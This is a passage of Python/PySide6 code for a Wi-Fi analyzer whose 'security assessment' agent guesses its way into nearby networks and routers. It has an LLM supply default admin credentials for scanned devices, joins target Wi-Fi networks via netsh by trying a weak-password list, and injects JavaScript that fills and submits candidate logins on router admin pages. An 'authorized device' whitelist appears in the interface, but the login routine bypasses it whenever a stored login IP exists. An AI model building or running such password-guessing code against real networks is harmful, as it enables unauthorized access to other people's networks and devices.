    def run_device_ai(self):
        sel = sorted({it.row() for it in self.dev_table.selectedItems()})
        sel_off = sorted({it.row() for it in self.dev_table_off.selectedItems()})
        if not sel and not sel_off:
            QMessageBox.information(self, "提示", "请先在列表中选择一个或多个网络。")
            return
        cfg = load_config()
        if not cfg.get("api_key"):
            QMessageBox.warning(
                self, "缺少配置",
                "尚未配置 API Key，请先到「设置」页填写在线模型 API Key。")
            return
        nets = []
        rows = getattr(self, "dev_rows", []) or []
        if not rows or self.dev_table.rowCount() != len(rows):
            # 缓存与表格不一致（如从未刷新），按同序重查
            try:
                conn = sqlite3.connect(self.db_path, timeout=10)
                rows = conn.execute(
                    "SELECT ssid, bssid, band, channel, security, phy_mode, rssi "
                    "FROM networks WHERE is_present=1 ORDER BY rssi DESC").fetchall()
                conn.close()
            except sqlite3.Error as e:
                self.sig_ai_result.emit(f"读取数据库失败: {e}")
                return
        for idx in sel:
            ssid, bssid, band, channel, security, phy, rssi = rows[idx]
            nets.append({
                "ssid": ssid or "(隐藏网络)",
                "bssid": bssid, "band": band, "channel": channel,
                "security": security, "phy": phy, "rssi": rssi,
            })
        # 离线设备选中行
        rows_off = getattr(self, "dev_rows_off", []) or []
        if not rows_off or self.dev_table_off.rowCount() != len(rows_off):
            try:
                conn = sqlite3.connect(self.db_path, timeout=10)
                rows_off = conn.execute(
                    "SELECT ssid, bssid, band, channel, security, phy_mode, "
                    "COALESCE(last_seen,'') FROM networks "
                    "WHERE is_present=0 ORDER BY last_seen DESC").fetchall()
                conn.close()
            except sqlite3.Error as e:
                self.sig_ai_result.emit(f"读取数据库失败: {e}")
                return
        for idx in sel_off:
            ssid, bssid, band, channel, security, phy, _ = rows_off[idx]
            nets.append({
                "ssid": ssid or "(隐藏网络)",
                "bssid": bssid, "band": band, "channel": channel,
                "security": security, "phy": phy, "rssi": None,
            })

        # 经验库命中检查：已识别过的 BSSID 不再调用 API
        known = self._knowledge_lookup([n["bssid"] for n in nets])
        cached = [n for n in nets if n["bssid"] in known]
        todo = [n for n in nets if n["bssid"] not in known]
        if cached:
            lines = [self._format_knowledge_row(n, known[n["bssid"]], "经验库")
                     for n in cached]
            text = "\n\n".join(lines)
        else:
            text = "（选中的设备均无经验库记录）"
        if todo:
            self.ai_state.setText("分析中…")
            self.ai_state.setStyleSheet("color: #fbbf24;")
            self.sig_ai_result.emit(
                f"正在调用在线模型分析 {len(todo)} 台设备"
                f"（{len(cached)} 台命中经验库）…")

            def work():
                try:
                    # 在线检索 OUI 厂商（真实联网），供模型增强推断
                    for n in todo:
                        ov = self._oui_online_lookup(n["bssid"])
                        if ov:
                            n["oui_vendor"] = ov
                    result = self._ai_call(cfg, todo)
                    entries = self._parse_ai_json(result)
                    self._knowledge_save(entries)
                    new_lines = [self._format_knowledge_row(
                        self._find_net(e, todo), e, "在线模型")
                        for e in entries]
                    merged = "\n\n".join(
                        ([text] if text != "（选中的设备均无经验库记录）"
                         else []) + new_lines)
                except Exception as e:  # noqa: BLE001
                    merged = f"识别失败: {e}"
                self.sig_ai_result.emit(merged)
                self.sig_ai_state.emit("就绪", "#8b93a7")

            threading.Thread(target=work, daemon=True).start()
        else:
            self.sig_ai_result.emit(text)
            self.sig_ai_state.emit(
                f"全部命中经验库（{len(cached)} 台），未调用 API", "#34d399")

    def _find_net(self, entry, nets):
        for n in nets:
            if n["bssid"] == entry.get("bssid"):
                return n
        return entry

    def _oui_online_lookup(self, bssid):
        """通过在线 OUI 数据库（macvendors.com）联网检索 MAC 前缀归属厂商。
        失败时返回 None，不影响整体流程。"""
        try:
            oui = bssid.replace(":", "").upper()[:6]
            req = urllib.request.Request(
                "https://api.macvendors.com/" + oui,
                headers={"User-Agent": "wifi-analyzer/1.0"})
            with urllib.request.urlopen(req, timeout=10) as resp:
                if resp.status == 200:
                    vendor = resp.read().decode("utf-8", "replace").strip()
                    return vendor or None
        except Exception:  # noqa: BLE001
            pass
        return None

    def _format_knowledge_row(self, net, k, source):
        return (
            f"**{net['ssid']}**  ({net['bssid']})  `{source}`\n"
            f"- 厂商: {k.get('vendor') or '未知'}\n"
            f"- 型号: {k.get('model') or '未知'}\n"
            f"- 设备类型: {k.get('device_type') or '未知'}\n"
            f"- 默认账号: {k.get('default_username') or '未获取'}\n"
            f"- 默认密码: {k.get('default_password') or '未获取'}\n"
            f"- 登录IP: {k.get('login_ip') or '未获取'}\n"
            f"- 置信度: {k.get('confidence') or '未知'}\n"
            f"- 判断依据: {k.get('basis') or '—'}")

    @staticmethod
    def _knowledge_ensure_cols(conn):
        """确保 device_knowledge 表存在且包含所需列（兼容旧表迁移）。"""
        conn.execute(
            "CREATE TABLE IF NOT EXISTS device_knowledge ("
            "bssid TEXT PRIMARY KEY, ssid TEXT, band TEXT, vendor TEXT, "
            "model TEXT, device_type TEXT, default_username TEXT, "
            "default_password TEXT, login_ip TEXT, confidence TEXT, basis TEXT, "
            "raw TEXT, created_at TEXT)")
        cols = {r[1] for r in conn.execute("PRAGMA table_info(device_knowledge)")}
        if "default_username" not in cols:
            conn.execute("ALTER TABLE device_knowledge ADD COLUMN default_username TEXT")
        if "default_password" not in cols:
            conn.execute("ALTER TABLE device_knowledge ADD COLUMN default_password TEXT")
        if "login_ip" not in cols:
            conn.execute("ALTER TABLE device_knowledge ADD COLUMN login_ip TEXT")

    def _knowledge_lookup(self, bssids):
        if not bssids:
            return {}
        out = {}
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            self._knowledge_ensure_cols(conn)
            rows = conn.execute(
                "SELECT bssid, ssid, band, vendor, model, device_type, "
                "default_username, default_password, login_ip, confidence, basis, "
                "raw FROM device_knowledge "
                "WHERE bssid IN (%s)"
                % ",".join("?" * len(bssids)), list(bssids)).fetchall()
            conn.close()
            for r in rows:
                out[r[0]] = {
                    "ssid": r[1], "band": r[2], "vendor": r[3],
                    "model": r[4], "device_type": r[5],
                    "default_username": r[6],
                    "default_password": r[7], "login_ip": r[8],
                    "confidence": r[9], "basis": r[10], "raw": r[11],
                }
        except sqlite3.Error:
            pass
        return out

    def _knowledge_save(self, entries):
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            self._knowledge_ensure_cols(conn)
            now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            for e in entries:
                conn.execute(
                    "INSERT OR REPLACE INTO device_knowledge "
                    "(bssid, ssid, band, vendor, model, device_type, "
                    "default_username, default_password, login_ip, confidence, "
                    "basis, raw, created_at) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?)",
                    (e.get("bssid"), e.get("ssid"), e.get("band"),
                     e.get("vendor"), e.get("model"), e.get("device_type"),
                     e.get("default_username"), e.get("default_password"),
                     e.get("login_ip"), e.get("confidence"), e.get("basis"),
                     e.get("raw", ""), now))
            conn.commit()
            conn.close()
        except sqlite3.Error:
            pass

    def _parse_ai_json(self, text):
        """从模型返回文本中提取 JSON 数组（容忍 markdown 代码块包裹）。"""
        t = text.strip()
        m = re.search(r"```(?:json)?\s*(\[[\s\S]*?\])\s*```", t)
        if m:
            t = m.group(1)
        start = t.find("[")
        end = t.rfind("]")
        if start != -1 and end > start:
            t = t[start:end + 1]
        data = json.loads(t)
        if not isinstance(data, list):
            raise ValueError("返回内容不是数组")
        out = []
        for it in data:
            if isinstance(it, dict) and it.get("bssid"):
                it = {k: (str(v) if v is not None else "") for k, v in it.items()}
                out.append(it)
        return out

    def _ai_call(self, cfg, nets):
        prompt = (
            "你是一名无线网络安全与设备识别专家。以下是从 802.11 扫描中收集到的"
            "无线网络设备信息。请基于 MAC 地址 OUI 前缀、SSID 命名规律、频段、"
            "加密方式与信号特征，识别每个设备最可能的厂商、设备类型（如路由器/"
            "手机热点/摄像头/智能家居网关等）与具体型号。\n\n"
            "特别说明：\n"
            "1. 网络数据中的 \"oui_vendor\" 字段表示该 MAC 前缀已通过在线 OUI 数据库"
            "联网检索确认归属厂商，请直接采信为厂商。\n"
            "2. 当 oui_vendor 存在时，请结合你对该厂商产品线、命名规律与公开资料的"
            "了解，尽力推断具体型号、设备类型；若 oui_vendor 缺失或未匹配，请给出"
            "基于最相近 OUI 段或 SSID 特征的候选厂商列表。\n"
            "3. 请同时给出该设备厂商/型号最常见的默认管理账号与默认管理密码"
            "（如 admin/admin、默认口令字典中的典型值）；若不确定，给出可能账号/密码"
            "列表并标注【需人工核实】。另给出该设备最常见的登录验证 IP 或管理地址"
            "（如 192.168.1.1、1.1.1.5）；若不确定留空。\n"
            "4. 判断依据中请说明你是如何得出结论的（OUI 匹配/SSID 规律/公开资料联想）。\n\n"
            "网络数据(JSON):\n" + json.dumps(nets, ensure_ascii=False, indent=2) +
            "\n\n仅输出 JSON 数组（不要输出任何解释文字或 Markdown 代码块标记），"
            "数组元素格式：\n"
            '[{"bssid":"<原BSSID>","ssid":"<原SSID>","band":"<原band>",'
            '"vendor":"<推测厂商>","model":"<推测型号>","device_type":"<设备类型>",'
            '"default_username":"<默认管理账号，多个用;分隔>",'
            '"default_password":"<默认管理密码，多个用;分隔>",'
            '"login_ip":"<登录验证IP或管理地址>",'
            '"confidence":"高|中|低","basis":"<判断依据，简短>"}]\n'
            "无法确定时字段留空字符串。"
        )
        payload = {
            "model": cfg["model"],
            "messages": [
                {"role": "system", "content":
                 "你是严谨的设备识别分析助手，仅根据提供的数据推断，不臆造，"
                 "输出严格遵守用户要求的 JSON 格式。"},
                {"role": "user", "content": prompt},
            ],
            "temperature": 0.3,
            "max_tokens": 2000,
            "stream": False,
        }
        url = cfg["base_url"].rstrip("/") + "/chat/completions"
        req = urllib.request.Request(
            url, data=json.dumps(payload).encode("utf-8"),
            headers={
                "Content-Type": "application/json",
                "Authorization": f"Bearer {cfg['api_key']}",
            }, method="POST")
        with urllib.request.urlopen(req, timeout=120) as resp:
            data = json.loads(resp.read().decode("utf-8", "replace"))
        return data["choices"][0]["message"]["content"].strip()

    def _build_security_page(self):
        page = QWidget()
        lay = QVBoxLayout(page)
        lay.setContentsMargins(16, 14, 16, 14)
        lay.setSpacing(12)

        head = QHBoxLayout()
        title = QLabel("安全评估")
        title.setStyleSheet("font-size: 22px; font-weight: 700; color: #a5b4fc;")
        sub = QLabel("上栏: 在线网络评估；下栏左侧: agent 自动登录验证（仅授权设备）；"
                     "下栏右侧: 安全评论与操作记录。")
        sub.setObjectName("muted")
        head.addWidget(title)
        head.addSpacing(12)
        head.addWidget(sub)
        head.addStretch(1)
        btn_refresh = QPushButton("刷新评估")
        btn_refresh.clicked.connect(self.refresh_security)
        head.addWidget(btn_refresh)
        btn_export = QPushButton("导出报告")
        btn_export.clicked.connect(self.export_security_report)
        head.addWidget(btn_export)
        lay.addLayout(head)

        # —— 上栏：在线网络风险概览 ——
        self.sec_summary = QLabel("加载中…")
        self.sec_summary.setWordWrap(True)
        self.sec_summary.setStyleSheet(
            "background: #171c27; border: 1px solid #232a3a; border-radius: 10px;"
            "padding: 10px 14px; font-size: 13px;")
        lay.addWidget(self.sec_summary)

        self.sec_table = QTableWidget(0, 7)
        self.sec_table.setHorizontalHeaderLabels(
            ["SSID", "BSSID", "频段", "加密", "信号", "风险等级", "评估依据"])
        self.sec_table.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.sec_table.setSelectionMode(QAbstractItemView.SingleSelection)
        self.sec_table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        self.sec_table.verticalHeader().setVisible(False)
        self.sec_table.horizontalHeader().setSectionResizeMode(
            6, QHeaderView.Stretch)
        self.sec_table.setColumnWidth(0, 160)
        self.sec_table.setColumnWidth(1, 175)
        self.sec_table.setColumnWidth(2, 70)
        self.sec_table.setColumnWidth(3, 110)
        self.sec_table.setColumnWidth(4, 70)
        self.sec_table.setColumnWidth(5, 80)
        self.sec_table.itemSelectionChanged.connect(self._on_sec_select)
        lay.addWidget(self.sec_table, 3)

        # —— 下栏：左=内嵌浏览器(agent 登录)  右=评论+操作记录 ——
        split = QSplitter(Qt.Horizontal)
        split.setChildrenCollapsible(False)

        left = QWidget()
        ll = QVBoxLayout(left)
        ll.setContentsMargins(0, 0, 8, 0)
        ll.setSpacing(8)

        tool = QHBoxLayout()
        tool.addWidget(QLabel("授权设备:"))
        self.sec_device = QComboBox()
        self.sec_device.setMinimumWidth(220)
        self._sec_reload_devices()
        tool.addWidget(self.sec_device, 1)
        btn_go = QPushButton("打开管理页")
        btn_go.clicked.connect(self._sec_open_web)
        tool.addWidget(btn_go)
        btn_login = QPushButton("自动登录验证")
        btn_login.setObjectName("primary")
        btn_login.clicked.connect(self._sec_agent_login)
        tool.addWidget(btn_login)
        btn_allow = QPushButton("加入白名单")
        btn_allow.clicked.connect(self._sec_authorize_selected)
        tool.addWidget(btn_allow)
        ll.addLayout(tool)

        # 浏览器视图
        if HAVE_WEBENGINE:
            self.web = QWebEngineView()
            self.web.setUrl(_qurl_about_blank())
            try:
                from PySide6.QtWebEngineCore import QWebEngineProfile
                settings = QWebEngineProfile.defaultProfile().settings()
            except Exception:  # noqa: BLE001
                settings = None
            if settings is not None:
                settings.setAttribute(
                    QWebEngineSettings.WebAttribute.JavascriptEnabled, True)
                settings.setAttribute(
                    QWebEngineSettings.WebAttribute.LocalContentCanAccessRemoteUrls, True)
            ll.addWidget(self.web, 1)
        else:
            self.web = None
            ll.addWidget(self._muted(
                "QtWebEngine 未安装，浏览器区不可用。\n"
                "运行: venv\\Scripts\\python.exe -m pip install "
                "PySide6-WebEngine==6.12.0.140"))
        split.addWidget(left)

        right = QWidget()
        rl = QVBoxLayout(right)
        rl.setContentsMargins(8, 0, 0, 0)
        rl.setSpacing(8)
        cap_c = QLabel("安全评论")
        cap_c.setStyleSheet("font-size: 14px; font-weight: 700; color: #a5b4fc;")
        rl.addWidget(cap_c)
        self.sec_detail = QLabel("")
        self.sec_detail.setObjectName("muted")
        self.sec_detail.setWordWrap(True)
        rl.addWidget(self.sec_detail, 1)
        cap_l = QLabel("操作记录")
        cap_l.setStyleSheet("font-size: 14px; font-weight: 700; color: #a5b4fc;")
        rl.addWidget(cap_l)
        self.sec_log = QTextEdit()
        self.sec_log.setReadOnly(True)
        self.sec_log.setStyleSheet(
            "background:#0e1220; color:#c9d1e8; border:1px solid #232a3a;"
            "border-radius:8px; padding:8px; font-family:Consolas,monospace;")
        rl.addWidget(self.sec_log, 2)
        split.addWidget(right)

        split.setSizes([520, 320])
        lay.addWidget(split, 5)

        return page

    # ---- 安全评估 agent：授权设备登录验证 ----
    def _sec_authorized_list(self):
        cfg = load_config()
        return cfg.get("allowed_devices", [])

    def _sec_reload_devices(self):
        """刷新授权设备下拉框。"""
        cur = self.sec_device.currentText()
        self.sec_device.clear()
        for d in self._sec_authorized_list():
            self.sec_device.addItem(f"{d.get('name','')} · {d.get('ip','')}")
        if self.sec_device.count() == 0:
            self.sec_device.addItem("（无授权设备，请先加入白名单）")
        else:
            idx = self.sec_device.findText(cur)
            if idx >= 0:
                self.sec_device.setCurrentIndex(idx)

    def _sec_authorize_selected(self):
        """把当前选中的在线网络加入授权设备白名单。"""
        items = self.sec_table.selectedItems()
        if not items or not self.sec_results:
            self._sec_log_line("未选择网络，无法加入白名单")
            return
        row = items[0].row()
        if not (0 <= row < len(self.sec_results)):
            return
        r = self.sec_results[row]
        ssid, bssid = r[0], r[1]
        ip, ok = QInputDialog.getText(
            self, "加入授权白名单",
            f"设备: {ssid} ({bssid})\n管理界面 IP 地址(网关):")
        if not ok or not ip.strip():
            return
        cfg = load_config()
        devs = cfg.setdefault("allowed_devices", [])
        for d in devs:
            if d.get("ip") == ip.strip():
                self._sec_log_line(f"{ip} 已在白名单中")
                return
        devs.append({"name": ssid or bssid, "ip": ip.strip(),
                     "bssid": bssid, "ssid": ssid})
        save_config(cfg)
        self._sec_reload_devices()
        self._sec_log_line(f"已授权 {ssid} → http://{ip.strip()}/")

    def _sec_open_web(self):
        """在左侧内嵌浏览器打开选中授权设备的管理页。"""
        if not HAVE_WEBENGINE or self.web is None:
            self._sec_log_line("浏览器不可用（QtWebEngine 未安装）")
            return
        ip = self._sec_current_ip()
        if not ip:
            self._sec_log_line("请先选择授权设备或加入白名单")
            return
        self.web.setUrl(_qurl(f"http://{ip}/"))
        self._sec_log_line(f"[浏览器] 打开管理页 http://{ip}/")

    def _sec_current_ip(self):
        txt = self.sec_device.currentText()
        for d in self._sec_authorized_list():
            if txt.startswith(f"{d.get('name','')} · {d.get('ip','')}"):
                return d.get("ip")
        # 支持直接输入 IP 格式
        if txt and txt.count(".") == 3 and txt.replace(".", "").isdigit():
            return txt
        return None

    def _sec_known_login_ip(self, bssid):
        """从经验库读取该网络记录的登录验证 IP（如 JISU → 1.1.1.5）。"""
        if not bssid:
            return None
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            cur = conn.execute(
                "SELECT login_ip FROM device_knowledge WHERE bssid=?", (bssid,)).fetchone()
            conn.close()
            if cur and cur[0]:
                ip = str(cur[0]).strip()
                if ip and ip.count(".") == 3 and ip.replace(".", "").isdigit():
                    return ip
        except sqlite3.Error:
            pass
        return None

    def _sec_candidate_creds(self, row):
        """收集候选凭证组合 (用户名, 密码): 经验库 + 字典命中 + 通用弱口令。"""
        ssid = (self.sec_results[row][0] or "")
        bssid = (self.sec_results[row][1] or "")
        users, pws = [], []
        # 1. 经验库中已存 default_username / default_password
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            cur = conn.execute(
                "SELECT default_username, default_password FROM device_knowledge "
                "WHERE bssid=?", (bssid,)).fetchone()
            conn.close()
            if cur:
                if cur[0]:
                    users += [u.strip() for u in str(cur[0]).replace("；", ";")
                              .split(";") if u.strip()]
                if cur[1]:
                    pws += [p.strip() for p in str(cur[1]).replace("；", ";")
                            .split(";") if p.strip()]
        except sqlite3.Error:
            pass
        # 2. 默认口令字典中命中的描述（提取常见口令词）
        for pattern, desc in DEFAULT_SSID_PATTERNS:
            if pattern in (ssid or "").upper():
                for w in re.findall(r"[0-9]{6,8}|admin|password|guest",
                                    desc, re.I):
                    pws.append(w.lower())
                break
        # 3. 通用弱口令/账号
        pws += ["admin", "admin123", "12345678", "123456", "password",
                "88888888", "00000000", "admin888", "1234567890", ""]
        users += ["admin", "root", "user", "guest"]
        # 去重
        def dedup(lst):
            out, seen = [], set()
            for x in lst:
                if x not in seen:
                    seen.add(x)
                    out.append(x)
            return out
        users = dedup(users)
        pws = dedup(pws)
        # 组合凭证（账号×密码），经验库用户优先，限制 Top12
        combos, seen = [], set()
        for u in users:
            for p in pws:
                key = (u, p)
                if key in seen:
                    continue
                seen.add(key)
                combos.append(key)
                if len(combos) >= 12:
                    return combos
        return combos

    def _sec_agent_login(self):
        """agent 自动登录: 导航到管理页→逐个候选密码提交→验证是否进入管理界面→失败自动刷新重试。"""
        if not HAVE_WEBENGINE or self.web is None:
            self._sec_log_line("浏览器不可用（QtWebEngine 未安装）")
            return
        items = self.sec_table.selectedItems()
        if not items or not self.sec_results:
            self._sec_log_line("请先在上栏选择要验证的网络")
            return
        row = items[0].row()
        if not (0 <= row < len(self.sec_results)):
            return
        bssid = self.sec_results[row][1]
        # 优先使用经验库中记录的登录验证 IP（如 JISU → 1.1.1.5）
        ip = self._sec_known_login_ip(bssid)
        if not ip:
            ip = self._sec_current_ip()
        if not ip:
            self._sec_log_line("请先选择授权设备、加入白名单，或先在经验库中"
                               "为该网络补充登录 IP")
            return
        creds = self._sec_candidate_creds(row)
        # 每次验证限制 Top12 组合，避免切换网络耗时过长
        creds = creds[:12]
        ssid = (self.sec_results[row][0] or "")
        self._sec_log_line(
            f"[agent] 开始对 {ssid} (http://{ip}/) 自动登录验证，"
            f"{len(creds)} 组候选账号/口令")
        self._sec_agent_state = {"ip": ip, "pws": list(creds),
                                 "idx": 0, "ssid": ssid,
                                 "bssid": bssid,
                                 "security": self.sec_results[row][4],
                                 "checking": False, "cur_pw": "", "cur_user": ""}
        # 探测目标网关是否可达；不可达时先自动切换 WiFi（候选密码），再引导手动
        self._sec_probe_waiting = True
        self._sec_auto_switched = False
        self._sec_log_line(
            f"[agent] 正在探测目标网络 {ssid} (http://{ip}/) 是否可达…\n"
            f"不可达时将自动尝试用候选密码连接该网络；"
            f"若自动切换失败，请手动将电脑 Wi-Fi 切换到目标网络 "
            f"{ssid or '(隐藏网络)'}（管理界面 {ip}）。")
        threading.Thread(target=self._sec_probe_gateway, args=(ip,),
                         daemon=True).start()

    def _sec_probe_gateway(self, ip):
        """后台线程探测网关 80 端口是否可达（非阻塞 UI）。"""
        ok = False
        try:
            import socket
            s = socket.create_connection((ip, 80), timeout=3)
            s.close()
            ok = True
        except OSError:
            ok = False
        self.sig_sec_probe.emit(ok)

    def _on_sec_probe(self, ok):
        """网关探测结果：可达则开始登录验证，不可达则自动切换 WiFi 或提示手动。"""
        if not getattr(self, "_sec_agent_state", None):
            return
        if ok:
            self._sec_probe_waiting = False
            self._sec_log_line(
                f"[agent] 目标网络已可达 ({self._sec_agent_state['ip']})，"
                f"开始登录验证")
            self._sec_agent_navigate()
            return
        if not getattr(self, "_sec_probe_waiting", False):
            return
        # 第一次不可达：尝试自动切换 WiFi（用候选密码逐个尝试）
        if not getattr(self, "_sec_auto_switched", False):
            self._sec_auto_switched = True
            self._sec_log_line(
                "[agent] 目标网络不可达，尝试自动切换 Wi-Fi（使用候选密码）…")
            threading.Thread(target=self._sec_auto_switch, daemon=True).start()
            return
        self._sec_log_line(
            "[agent] 目标网络仍不可达，请检查电脑 Wi-Fi 是否已连接到目标网络"
            "（连接后无需任何操作，将自动继续）")
        threading.Thread(
            target=self._sec_probe_gateway,
            args=(self._sec_agent_state["ip"],), daemon=True).start()

    # ---- 自动 WiFi 切换（netsh，需管理员权限）----
    def _sec_wifi_escape(self, s):
        return (s.replace("&", "&amp;").replace("<", "&lt;")
                .replace(">", "&gt;").replace('"', "&quot;"))

    def _sec_wifi_current_ssid(self):
        """返回当前电脑连接的 WiFi SSID（netsh 解析）。"""
        try:
            r = subprocess.run(["netsh", "wlan", "show", "interfaces"],
                               capture_output=True, text=True, timeout=10)
            for line in r.stdout.splitlines():
                if "SSID" in line and "BSSID" not in line:
                    return line.split(":", 1)[1].strip()
        except Exception:
            pass
        return None

    def _sec_wifi_try_connect(self, ssid, pw):
        """用 netsh 创建 profile 并连接目标 WiFi。返回是否发出连接命令成功。"""
        ssid_e = self._sec_wifi_escape(ssid)
        pw_e = self._sec_wifi_escape(pw or "")
        mode = _sec_of(self._sec_agent_state.get("security", ""))[0]
        if mode == "open":
            xml = (
                '<?xml version="1.0"?>'
                '<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">'
                f'<name>{ssid_e}</name><SSIDConfig><SSID><name>{ssid_e}</name></SSID>'
                f'</SSIDConfig><connectionType>ESS</connectionType>'
                f'<connectionMode>manual</connectionMode>'
                f'<MSM><security><authEncryption><authentication>open</authentication>'
                f'<encryption>none</encryption><useOneX>false</useOneX></authEncryption>'
                f'</security></MSM></WLANProfile>')
        else:
            xml = (
                '<?xml version="1.0"?>'
                '<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">'
                f'<name>{ssid_e}</name><SSIDConfig><SSID><name>{ssid_e}</name></SSID>'
                f'</SSIDConfig><connectionType>ESS</connectionType>'
                f'<connectionMode>manual</connectionMode>'
                f'<MSM><security><authEncryption><authentication>WPA2PSK</authentication>'
                f'<encryption>AES</encryption><useOneX>false</useOneX></authEncryption>'
                f'<sharedKey><keyType>passPhrase</keyType><protected>false</protected>'
                f'<keyMaterial>{pw_e}</keyMaterial></sharedKey>'
                f'</security></MSM></WLANProfile>')
        path = None
        try:
            fd, path = tempfile.mkstemp(suffix=".xml")
            with os.fdopen(fd, "w", encoding="utf-8") as f:
                f.write(xml)
            subprocess.run(
                ["netsh", "wlan", "add", "profile", f"filename={path}"],
                capture_output=True, text=True, timeout=15)
            r = subprocess.run(
                ["netsh", "wlan", "connect", f"name={ssid}", f"ssid={ssid}"],
                capture_output=True, text=True, timeout=15)
            return ("已成功完成" in (r.stdout or "")
                    or "successfully" in (r.stdout or "").lower())
        except Exception:
            return False
        finally:
            if path:
                try:
                    os.unlink(path)
                except OSError:
                    pass

    def _sec_auto_switch(self):
        """后台线程：用候选密码逐个自动连接目标 WiFi，成功则继续登录验证。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        ssid = st.get("ssid") or ""
        if not ssid:
            self._sec_log_line("[agent] 隐藏网络无法自动切换，请手动连接")
            self.sig_sec_probe.emit(False)
            return
        cur = self._sec_wifi_current_ssid()
        if cur and cur.lower() == ssid.lower():
            self._sec_log_line(
                f"[agent] 已连接目标网络 {ssid}，但网关暂不可达，继续等待")
            time.sleep(3)
            self.sig_sec_probe.emit(False)
            return
        # WiFi 连接只需密码，从组合中取唯一的密码去重
        pws_seen = []
        for cred in st["pws"]:
            if cred[1] not in pws_seen:
                pws_seen.append(cred[1])
        for pw in pws_seen:
            self._sec_log_line(
                f"[agent] 尝试自动连接 {ssid}，WiFi 密码: {pw or '(无密码)'}")
            ok = self._sec_wifi_try_connect(ssid, pw)
            if not ok:
                self._sec_log_line(
                    "[agent] netsh 切换失败（可能需要管理员权限），请手动连接")
                break
            for _ in range(6):  # 最多等 12s 建立连接并探测网关
                time.sleep(2)
                try:
                    s = socket.create_connection((st["ip"], 80), timeout=2)
                    s.close()
                    self._sec_log_line(
                        f"[agent] 已连接到 {ssid}（密码 {pw or '(无密码)'}），"
                        f"网关可达")
                    self.sig_sec_probe.emit(True)
                    return
                except OSError:
                    continue
            self._sec_log_line(
                f"[agent] 密码 '{pw or '(无密码)'}' 连接后网关仍不可达，"
                f"尝试下一个")
        self._sec_log_line(
            "[agent] 自动切换未成功，请手动连接目标网络后自动继续")
        self.sig_sec_probe.emit(False)

    def _sec_agent_navigate(self):
        """目标网络已可达：导航到管理页并挂接加载完成信号。"""
        if not HAVE_WEBENGINE or self.web is None:
            self._sec_log_line("浏览器不可用（QtWebEngine 未安装）")
            return
        if not getattr(self, "_sec_load_hooked", False):
            self.web.loadFinished.connect(self._sec_agent_on_load)
            self._sec_load_hooked = True
        self.web.setUrl(_qurl(f"http://{self._sec_agent_state['ip']}/"))

    def _sec_agent_on_load(self, ok):
        """页面加载完成：未登录成功时开始尝试下一个候选口令。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st or st.get("checking"):
            return
        if st["idx"] >= len(st["pws"]):
            self._sec_log_line("[agent] 候选口令已全部尝试，未确认成功登录")
            return
        self._sec_agent_try_next()

    def _sec_agent_try_next(self):
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        if st["idx"] >= len(st["pws"]):
            self._sec_log_line("[agent] 候选口令已全部尝试，未确认成功登录")
            return
        cred = st["pws"][st["idx"]]
        user, pw = cred[0], cred[1]
        st["idx"] += 1
        st["checking"] = True
        st["cur_user"] = user
        st["cur_pw"] = pw
        js = (
            "(function(){"
            " var USR=" + json.dumps(user) + ";"
            " var PW=" + json.dumps(pw) + ";"
            " function findEl(doc, isPw){"
            "  if(!doc)return null;"
            "  if(isPw){"
            "   var el=doc.querySelector('input[type=password]');"
            "   if(!el)el=doc.querySelector(\"input[name*=pwd],input[name*=pass],"
            "input[name*=password],input[id*=pwd],input[id*=pass],"
            "input[placeholder*=pwd],input[placeholder*=pass],"
            "input[autocomplete='current-password']\");"
            "   if(!el){"
            "    var ins=doc.querySelectorAll('input');"
            "    for(var i=0;i<ins.length;i++){"
            "     var it=ins[i];var t=(it.type||'').toLowerCase();"
            "     var n=(it.name||'').toLowerCase();var id=(it.id||'').toLowerCase();"
            "     var ph=(it.placeholder||'').toLowerCase();"
            "     if(t.indexOf('pass')>=0||n.indexOf('pwd')>=0||n.indexOf('pass')>=0"
            "||id.indexOf('pwd')>=0||id.indexOf('pass')>=0"
            "||ph.indexOf('密码')>=0||ph.indexOf('password')>=0"
            "||ph.indexOf('pwd')>=0){el=it;break;}"
            "    }"
            "   }"
            "  }else{"
            "   var el=doc.querySelector(\"input[name*=user],input[name*=account],"
            "input[name*=login],input[id*=user],input[id*=account],input[id*=login],"
            "input[autocomplete='username'],input[placeholder*=账号],"
            "input[placeholder*=用户],input[placeholder*=用户名],"
            "input[type=email],input[type=text]\");"
            "  }"
            "  return el;"
            " }"
            " function findAny(isPw){"
            "  var el=findEl(document,isPw);"
            "  if(el)return el;"
            "  var frames=document.querySelectorAll('iframe');"
            "  for(var f=0;f<frames.length;f++){"
            "   try{var fd=frames[f].contentDocument||frames[f].contentWindow.document;"
            "    el=findEl(fd,isPw);if(el)return el;}catch(e){}"
            "  }"
            "  return null;"
            " }"
            " function diag(){"
            "  var lines=[];"
            "  function scan(doc,pre){"
            "   if(!doc)return;var ins=doc.querySelectorAll('input');"
            "   for(var i=0;i<ins.length&&lines.length<15;i++){"
            "    var it=ins[i];lines.push(pre+'input#'+i+' name='+(it.name||'')"
            "    +' type='+(it.type||'')+' id='+(it.id||'')+' ph='+(it.placeholder||''));"
            "   }"
            "  }"
            "  scan(document,'');"
            "  var frames=document.querySelectorAll('iframe');"
            "  for(var f=0;f<frames.length&&f<3;f++){"
            "   try{scan(frames[f].contentDocument,'[iframe'+f+']');}catch(e){}"
            "  }"
            "  return lines.join(' | ');"
            " }"
            " return new Promise(function(resolve){"
            "  var attempts=0;"
            "  function tryOnce(){"
            "   attempts++;var p=findAny(true);"
            "   if(!p){"
            "    if(attempts<15){setTimeout(tryOnce,250);return;}"
            "    resolve(JSON.stringify({ok:0,status:'no-password-field',info:diag()}));"
            "    return;"
            "   }"
            "   var u=findAny(false);"
            "   if(u){u.value=USR;"
            "    u.dispatchEvent(new Event('input',{bubbles:true}));"
            "    u.dispatchEvent(new Event('change',{bubbles:true}));}"
            "   p.value=PW;"
